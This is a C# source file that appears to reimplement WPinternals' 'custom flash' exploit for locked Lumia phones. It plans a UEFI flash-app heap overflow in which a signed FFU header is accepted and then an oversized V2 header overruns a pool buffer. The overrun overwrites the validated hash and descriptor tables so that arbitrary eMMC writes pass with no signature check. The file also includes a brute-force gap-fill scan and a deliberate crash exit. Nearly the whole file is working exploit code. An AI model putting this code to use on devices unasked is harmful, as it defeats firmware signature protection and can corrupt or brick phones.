using System.Security.Cryptography;
using Wmbe.Core.Models;

namespace Wmbe.Core.Engines;

/// <summary>A region of the phone's eMMC to write during a custom flash: a start sector plus the raw bytes.</summary>
public sealed record CustomFlashPart(uint StartSector, byte[] Data)
{
    /// <summary>Optional label used in progress text (e.g. "Enabling Test Signing").</summary>
    public string? ProgressText { get; init; }
}

/// <summary>One flash payload: a chunk of data, its SHA-256 hash and the disk chunk index(es) it lands on.</summary>
public sealed class CustomFlashPayload
{
    public required uint[] TargetLocations { get; init; }
    public required byte[][] ChunkHashes { get; init; }
    public int PartIndex { get; init; }
    public long PartOffset { get; init; }
    public uint ChunkCount => (uint)ChunkHashes.Length;

    /// <summary>Bytes this payload adds to the FFU security header's hash table (0x20 per chunk).</summary>
    public uint SecurityHeaderSize => 0x20u * ChunkCount;

    /// <summary>Bytes this payload adds to the FFU store header's descriptor table (0x08 per location + 0x08).</summary>
    public uint StoreHeaderSize => 0x08u * ((uint)TargetLocations.Length + 1);
}

/// <summary>
/// Plans WPinternals' Spec B <b>custom flash</b> — the UEFI flash-app memory-corruption exploit that lets a
/// <em>locked</em> Lumia (flash protocol 2.x, e.g. the 950) accept attacker-controlled writes:
///
/// <para>A genuine <b>signed</b> FFU header is imported first, so the phone validates its signature and
/// builds the security-header (hash table) and store-header (write-descriptor table) pools in its heap.
/// Then a V2 header is streamed whose declared total length exceeds its allocated pool buffer, so the
/// writes at increasing offsets overrun that buffer and overwrite the already-validated tables with LES's
/// own copies — now carrying descriptors and SHA-256 hashes for <em>our</em> chunks. Subsequent payload
/// chunks are therefore written wherever LES said, with no signature check on the new descriptors.</para>
///
/// <para>The heap layout is predicted with <see cref="LumiaUefiHeapSim"/>; the gap size that makes the
/// layout come true is brute-forced over many attempts (<see cref="LumiaGapFillScan"/>), rebooting the
/// phone between attempts. Reimplemented from reverse-engineering WPinternals (open source, cross-checked
/// against the desktop 2.8 binary) — no code copied. Pure and unit-tested; the engine sends the packets.</para>
/// </summary>
public static class LumiaCustomFlashPlanner
{
    /// <summary>Builds one payload per chunk of every part (WPinternals' non-optimized payload list), in order.</summary>
    public static List<CustomFlashPayload> BuildPayloads(IReadOnlyList<CustomFlashPart> parts, int chunkSize)
    {
        if (chunkSize <= 0) throw new ArgumentOutOfRangeException(nameof(chunkSize));
        var payloads = new List<CustomFlashPayload>();
        using var sha = SHA256.Create();
        for (int j = 0; j < parts.Count; j++)
        {
            var part = parts[j];
            if (part.Data.Length % chunkSize != 0)
                throw new ArgumentException($"Part {j}: data length {part.Data.Length} is not a multiple of the FFU chunk size {chunkSize}.", nameof(parts));
            if ((part.StartSector * 0x200UL % (ulong)chunkSize) != 0)
                throw new ArgumentException($"Part {j}: start sector {part.StartSector} is not chunk-aligned.", nameof(parts));

            for (long off = 0; off < part.Data.Length; off += chunkSize)
            {
                var chunk = new byte[chunkSize];
                Buffer.BlockCopy(part.Data, (int)off, chunk, 0, chunkSize);
                uint location = (uint)(part.StartSector * 0x200UL / (ulong)chunkSize) + (uint)(off / chunkSize);
                payloads.Add(new CustomFlashPayload
                {
                    TargetLocations = new[] { location },
                    ChunkHashes = new[] { sha.ComputeHash(chunk) },
                    PartIndex = j,
                    PartOffset = off
                });
            }
        }
        return payloads;
    }

    /// <summary>
    /// Plans one flashing phase of one exploit attempt: allocates the headers on the simulated heap,
    /// injects the GPT descriptor and this phase's descriptors/hashes, and returns the exact V2 header
    /// packets to send (gap fill, then the oversized partial-header writes) before the payload chunks.
    /// </summary>
    /// <param name="securityHeader">The profile FFU's whole security header (chunk-padded).</param>
    /// <param name="imageHeader">The profile FFU's whole image header.</param>
    /// <param name="storeHeader">The profile FFU's whole store header.</param>
    /// <param name="gptChunk">The phone's current GPT chunk (chunkSize bytes), possibly already edited.</param>
    /// <param name="payloads">All payloads for this flash (from <see cref="BuildPayloads"/>).</param>
    /// <param name="phaseStartPayload">Index of the first payload of this phase.</param>
    /// <param name="chunkSize">FFU chunk size in bytes.</param>
    /// <param name="writeBufferSize">The phone's advertised write buffer size.</param>
    /// <param name="gapFill">This attempt's gap-fill size (see <see cref="LumiaGapFillScan"/>).</param>
    /// <param name="assumeImageHeaderFallsInGap">When false the image header is modelled as its own pool block.</param>
    /// <param name="clearFlashingStatusAtEnd">Whether the flash status should be cleared at the end (normal exit vs. crash exit).</param>
    /// <param name="flashInProgress">Whether the phone already accepted a payload in a previous phase.</param>
    public static CustomFlashAttempt PlanAttempt(
        byte[] securityHeader, byte[] imageHeader, byte[] storeHeader, byte[] gptChunk,
        IReadOnlyList<CustomFlashPayload> payloads, int phaseStartPayload,
        int chunkSize, uint writeBufferSize, uint gapFill,
        bool assumeImageHeaderFallsInGap = true, bool clearFlashingStatusAtEnd = true, bool flashInProgress = false)
    {
        var heap = new LumiaUefiHeapSim();
        var security = heap.AllocatePool((uint)securityHeader.Length);
        security.WriteContent(heap, securityHeader, 0, securityHeader.Length);
        LumiaHeapAllocation? image = null;
        if (!assumeImageHeaderFallsInGap)
        {
            image = heap.AllocatePool((uint)imageHeader.Length);
            image.WriteContent(heap, imageHeader, 0, imageHeader.Length);
        }
        var store = heap.AllocatePool((uint)storeHeader.Length);
        store.WriteContent(heap, storeHeader, 0, storeHeader.Length);

        uint exploitHeaderSize = gapFill + (uint)chunkSize;
        var partial = heap.AllocatePool(exploitHeaderSize);

        var attempt = new CustomFlashAttempt
        {
            Heap = heap,
            Security = security,
            Image = image,
            Store = store,
            Partial = partial,
            GapFill = gapFill,
            ExploitHeaderSize = exploitHeaderSize
        };

        // ---- Table injection (mirrors the phone's validated tables, extended with our own entries) ----
        uint catalogSize = ReadUInt32(heap.Buffer, (int)(security.ContentStart + 0x18));
        uint newDescriptorOffset = 0xF8;
        uint newHashOffset = 0x20 + catalogSize;
        uint descriptorLength = 0, descriptorCount = 0, hashTableSize;

        // The phone's own header hashes stay; ours are appended after them.
        hashTableSize = (uint)((imageHeader.Length + storeHeader.Length) / chunkSize * 0x20);
        newHashOffset += hashTableSize;

        uint hashSpace = (uint)securityHeader.Length - newHashOffset;
        uint descriptorSpace = (uint)storeHeader.Length - newDescriptorOffset;

        // How many payloads fit in the remaining table space? If they don't all fit, more phases follow.
        uint securitySize = flashInProgress ? 0 : 0x20u;   // the GPT chunk's hash
        uint storeSize = flashInProgress ? 0 : 0x10u;      // the GPT chunk's descriptor
        int count = 0;
        bool headersFull = false;
        for (int i = phaseStartPayload; i < payloads.Count; i++)
        {
            uint nextSecurity = securitySize + payloads[i].SecurityHeaderSize;
            uint nextStore = storeSize + payloads[i].StoreHeaderSize;
            if (nextSecurity > hashSpace || nextStore > descriptorSpace) { headersFull = true; break; }
            securitySize = nextSecurity;
            storeSize = nextStore;
            count++;
        }

        hashTableSize += securitySize;
        descriptorCount += (uint)count + (flashInProgress ? 0u : 1u);
        descriptorLength += storeSize;
        if (!clearFlashingStatusAtEnd || headersFull) descriptorCount++;

        WriteUInt32(heap.Buffer, (int)(store.ContentStart + 0xD4), descriptorLength);  // WriteDescriptorLength
        WriteUInt32(heap.Buffer, (int)(store.ContentStart + 0xD0), descriptorCount);   // WriteDescriptorCount
        WriteUInt32(heap.Buffer, (int)(security.ContentStart + 0x1C), hashTableSize);  // HashTableSize
        WriteUInt32(heap.Buffer, (int)(store.ContentStart + 0xEC), 0);                 // FlashOnlyTableLength
        WriteUInt32(heap.Buffer, (int)(store.ContentStart + 0xE8), 1);                 // FlashOnlyTableCount

        // First descriptor: the GPT chunk (only while no payload was accepted yet).
        if (!flashInProgress)
        {
            WriteDescriptor(heap, store, ref newDescriptorOffset, 1, 1, new[] { 0u });
            WriteHash(heap, security, ref newHashOffset, SHA256.HashData(gptChunk.AsSpan(0, chunkSize)));
        }

        for (int i = 0; i < count; i++)
        {
            var p = payloads[phaseStartPayload + i];
            WriteDescriptor(heap, store, ref newDescriptorOffset, (uint)p.TargetLocations.Length, p.ChunkCount, p.TargetLocations);
            foreach (var hash in p.ChunkHashes) WriteHash(heap, security, ref newHashOffset, hash);
        }

        attempt.HeadersFull = headersFull;
        attempt.PhasePayloadStart = phaseStartPayload;
        attempt.PhasePayloadCount = count;

        // ---- The exploit's V2 header packet sequence ----
        // 1) The gap-fill header: declares gapFill bytes, sends only one page, so the phone allocates the
        //    buffer but doesn't process it. Fills the memory gap so the real headers land predictably.
        if (gapFill > LumiaUefiHeapSim.PageSize)
            attempt.GapFillPacket = LumiaFlashProtocol.BuildFfuHeaderV2(gapFill, 0, new byte[LumiaUefiHeapSim.PageSize]);

        // 2) The oversized partial header: declared total = gapFill + chunk, first page at offset 0.
        attempt.PartialHeaderPacket = LumiaFlashProtocol.BuildFfuHeaderV2(exploitHeaderSize, 0, new byte[LumiaUefiHeapSim.PageSize]);

        // 3) The remaining writes: ever-growing declared totals, offsets increasing, content taken from the
        //    simulated heap — the bytes past the partial buffer are our modified store/image/security tables.
        uint remaining = security.TailEnd + 1 - partial.ContentStart - LumiaUefiHeapSim.PageSize;
        uint offset = LumiaUefiHeapSim.PageSize;
        var page = new byte[LumiaUefiHeapSim.PageSize];
        while (remaining > 0)
        {
            uint fill = Math.Min(remaining, writeBufferSize);
            var data = new byte[fill];
            partial.ReadContent(heap, offset, data, 0, (int)fill);
            attempt.OffsetWrites.Add(new CustomFlashOffsetWrite(LumiaFlashProtocol.BuildFfuHeaderV2(offset + fill + 1, offset, data), offset + fill + 1));
            remaining -= fill;
            offset += fill;
        }
        attempt.LastHeaderV2Size = attempt.OffsetWrites.Count > 0 ? attempt.OffsetWrites[^1].DeclaredTotal : 0;
        return attempt;
    }

    /// <summary>
    /// Plans the deliberate crash-exit used when the flashing status must NOT be written back to NV
    /// (unlock phase 1): zeroing the two allocation sizes in the simulated heads makes the phone crash
    /// while freeing the headers on reboot, so it drops to emergency mode instead of flushing NV.
    /// </summary>
    public static void PlanCrashExit(CustomFlashAttempt attempt)
    {
        WriteUInt32(attempt.Heap.Buffer, (int)(attempt.Security.HeadStart + 4), 0);
        WriteUInt32(attempt.Heap.Buffer, (int)(attempt.Store.HeadStart + 4), 0);
    }

    private static void WriteDescriptor(LumiaUefiHeapSim heap, LumiaHeapAllocation store, ref uint offset, uint locationCount, uint chunkCount, uint[] locations)
    {
        WriteUInt32(heap.Buffer, (int)(store.ContentStart + offset), locationCount);
        WriteUInt32(heap.Buffer, (int)(store.ContentStart + offset + 4), chunkCount);
        offset += 8;
        foreach (var location in locations)
        {
            WriteUInt32(heap.Buffer, (int)(store.ContentStart + offset), 0); // disk access method 0 = from begin
            WriteUInt32(heap.Buffer, (int)(store.ContentStart + offset + 4), location);
            offset += 8;
        }
    }

    private static void WriteHash(LumiaUefiHeapSim heap, LumiaHeapAllocation security, ref uint offset, byte[] hash)
    {
        Buffer.BlockCopy(hash, 0, heap.Buffer, (int)(security.ContentStart + offset), 0x20);
        offset += 0x20;
    }

    internal static uint ReadUInt32(byte[] b, int off) =>
        (uint)(b[off] | (b[off + 1] << 8) | (b[off + 2] << 16) | (b[off + 3] << 24));

    internal static void WriteUInt32(byte[] b, int off, uint v)
    {
        b[off] = (byte)v; b[off + 1] = (byte)(v >> 8); b[off + 2] = (byte)(v >> 16); b[off + 3] = (byte)(v >> 24);
    }
}

/// <summary>One V2 header write of an exploit attempt, plus the total header length it declared.</summary>
public sealed record CustomFlashOffsetWrite(byte[] Packet, uint DeclaredTotal);

/// <summary>The plan for one flashing phase of one exploit attempt (see <see cref="LumiaCustomFlashPlanner"/>).</summary>
public sealed class CustomFlashAttempt
{
    public required LumiaUefiHeapSim Heap { get; init; }
    public required LumiaHeapAllocation Security { get; init; }
    public LumiaHeapAllocation? Image { get; init; }
    public required LumiaHeapAllocation Store { get; init; }
    public required LumiaHeapAllocation Partial { get; init; }
    public required uint GapFill { get; init; }
    public required uint ExploitHeaderSize { get; init; }

    /// <summary>Gap-fill V2 header, sent before the signed V1 header; null when gapFill is one page or less.</summary>
    public byte[]? GapFillPacket { get; set; }
    /// <summary>The oversized partial-header's first page, sent after the signed V1 header.</summary>
    public byte[] PartialHeaderPacket { get; set; } = Array.Empty<byte>();
    /// <summary>The remaining partial-header writes (the pool-buffer overrun).</summary>
    public List<CustomFlashOffsetWrite> OffsetWrites { get; } = new();
    public uint LastHeaderV2Size { get; set; }

    public bool HeadersFull { get; set; }
    public int PhasePayloadStart { get; set; }
    public int PhasePayloadCount { get; set; }
}

/// <summary>
/// The brute-force gap-fill scan of the Spec B custom-flash exploit. The correct gap size depends on the
/// phone's heap state, so WPinternals estimates it from the size of the phone's BootMgrApp.efi (the app
/// whose exit leaves the big free heap range) and then scans around that estimate, alternating the USB
/// async-buffer allocation and, as a last resort, whether the image header falls in the gap. Each failed
/// attempt costs a phone reboot. Reimplemented from the reverse-engineered scan; pure and unit-tested.
/// </summary>
public sealed class LumiaGapFillScan
{
    private readonly uint _chunkSize;
    public uint EstimatedGapFill { get; }
    public uint MaximumGapFill { get; }
    public int MaximumAttempts { get; }

    public int AttemptCount { get; private set; }
    public uint CurrentGapFill { get; private set; }
    public bool AssumeImageHeaderFallsInGap { get; private set; } = true;
    public bool AllocateAsyncBuffersOnPhone { get; private set; } = true;
    public bool Exhausted { get; private set; }

    public LumiaGapFillScan(uint bootMgrAppSize, uint chunkSize)
    {
        if (chunkSize == 0) throw new ArgumentOutOfRangeException(nameof(chunkSize));
        _chunkSize = chunkSize;
        EstimatedGapFill = RoundDownToChunks(bootMgrAppSize - 0x18000);
        MaximumGapFill = RoundUpToChunks(2 * bootMgrAppSize);
        MaximumAttempts = (int)((MaximumGapFill / chunkSize + 1) * 4);
        CurrentGapFill = EstimatedGapFill;
    }

    /// <summary>Starts the scan at an explicitly known good gap fill (a previously found flashing profile).</summary>
    public void StartAt(uint gapFill) => CurrentGapFill = gapFill;

    /// <summary>Registers the parameters of the attempt just made. Call <see cref="Next"/> after a failure.</summary>
    public void Next()
    {
        if (Exhausted) return;
        AttemptCount++;
        if (!AllocateAsyncBuffersOnPhone)
        {
            // Same gap fill, but without the async buffers this time.
            AllocateAsyncBuffersOnPhone = true;
            AdvanceGapFill();
        }
        else
        {
            AllocateAsyncBuffersOnPhone = false;
        }
    }

    private void AdvanceGapFill()
    {
        uint old = CurrentGapFill;
        if (old <= EstimatedGapFill)
        {
            CurrentGapFill = EstimatedGapFill + (EstimatedGapFill - old) + _chunkSize;
            if (CurrentGapFill > MaximumGapFill)
            {
                if (old > 0) CurrentGapFill = old - _chunkSize;
                else if (AssumeImageHeaderFallsInGap) { AssumeImageHeaderFallsInGap = false; CurrentGapFill = EstimatedGapFill; }
                else Exhausted = true;
            }
        }
        else
        {
            if (old <= EstimatedGapFill * 2)
            {
                CurrentGapFill = EstimatedGapFill - (old - EstimatedGapFill);
            }
            else
            {
                CurrentGapFill = old + _chunkSize;
                if (CurrentGapFill > MaximumGapFill)
                {
                    if (AssumeImageHeaderFallsInGap) { AssumeImageHeaderFallsInGap = false; CurrentGapFill = EstimatedGapFill; }
                    else Exhausted = true;
                }
            }
        }
    }

    private uint RoundDownToChunks(uint size) => size % _chunkSize == 0 ? size : size / _chunkSize * _chunkSize;
    private uint RoundUpToChunks(uint size) => size % _chunkSize == 0 ? size : (size / _chunkSize + 1) * _chunkSize;

    /// <summary>The reserved-sector count at the start of EFIESP that must be preserved (from the FFU's EFIESP header at offset 0xE).</summary>
    public static uint GetReservedSectors(FfuUnlockImage ffu, GptPartition efiesp)
    {
        byte[] efiespPartition = ffu.GetPartition("EFIESP");
        if (efiespPartition.Length < 0x10) return 1;
        // Offset 0xE is a u16: number of reserved sectors at the start of EFIESP
        return BitConverter.ToUInt16(efiespPartition, 0xE);
    }
}
